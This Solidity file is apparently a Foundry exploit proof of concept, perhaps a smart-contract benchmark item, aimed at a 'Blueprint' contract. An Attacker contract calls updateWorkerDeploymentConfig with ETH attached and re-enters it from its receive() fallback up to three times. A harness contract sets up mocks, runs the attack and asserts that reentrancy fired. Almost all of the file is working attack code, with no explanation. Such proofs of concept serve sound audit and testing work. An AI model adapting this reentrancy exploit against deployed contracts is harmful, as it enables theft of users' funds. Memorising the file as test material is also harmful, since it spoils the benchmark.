// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

interface IERC20Min_9114_L10b1_r3 {
    function approve(address spender, uint256 amount) external returns (bool);
}

interface IBlueprint_9114_L10b1_r3 {
    function createAgentWithToken(bytes32 projectId, string memory base64Proposal, address privateWorkerAddress, string memory serverURL, address tokenAddress) external returns (bytes32);
    function updateWorkerDeploymentConfig(address tokenAddress, bytes32 projectId, bytes32 requestID, string memory updatedBase64Config) external;
}

contract Attacker_9114_L10b1_r3 {
    IBlueprint_9114_L10b1_r3 public immutable blueprint;
    address public immutable token;
    bytes32 public projectId;
    bytes32 public requestID;
    uint256 public reentryCount;

    constructor(address _blueprint, address _token) {
        blueprint = IBlueprint_9114_L10b1_r3(_blueprint);
        token = _token;
        IERC20Min_9114_L10b1_r3(_token).approve(_blueprint, type(uint256).max);
    }

    function createDeployment(bytes32 _projectId, string memory base64Proposal, string memory serverURL)
        external
        returns (bytes32)
    {
        return blueprint.createAgentWithToken(_projectId, base64Proposal, address(0), serverURL, token);
    }

    function attack(bytes32 _projectId, bytes32 _requestID) external payable {
        projectId = _projectId;
        requestID = _requestID;
        (bool ok,) = address(blueprint).call{value: msg.value}(
            abi.encodeWithSignature(
                "updateWorkerDeploymentConfig(address,bytes32,bytes32,string)",
                token,
                _projectId,
                _requestID,
                "malicious-config"
            )
        );
        require(ok, "attack failed");
    }

    receive() external payable {
        if (reentryCount < 3) {
            reentryCount++;
            blueprint.updateWorkerDeploymentConfig(token, projectId, requestID, "reentrant-config");
        }
    }
}

contract Exploit_9114_L10b1_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        bytes32 pid = bytes32(uint256(0x2723a34e38d0f0aa09ce626f00aa23c0464b52c75516cf3203cc4c9afeaf2980));
        address worker = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 1 ether);

        Attacker_9114_L10b1_r3 attacker = new Attacker_9114_L10b1_r3(address(blueprint), address(mockToken));
        _attacker(address(attacker));
        _measureToken(address(mockToken));

        mockToken.mint(address(attacker), 100 ether);
        vm.deal(address(attacker), 10 ether);

        bytes32 requestID = attacker.createDeployment(pid, "base64Proposal", "https://server");

        vm.prank(worker);
        blueprint.submitDeploymentRequest(pid, requestID);

        attacker.attack{value: 2 ether}(pid, requestID);

        assertGt(attacker.reentryCount(), 0, "reentrancy did not trigger");
    }
}
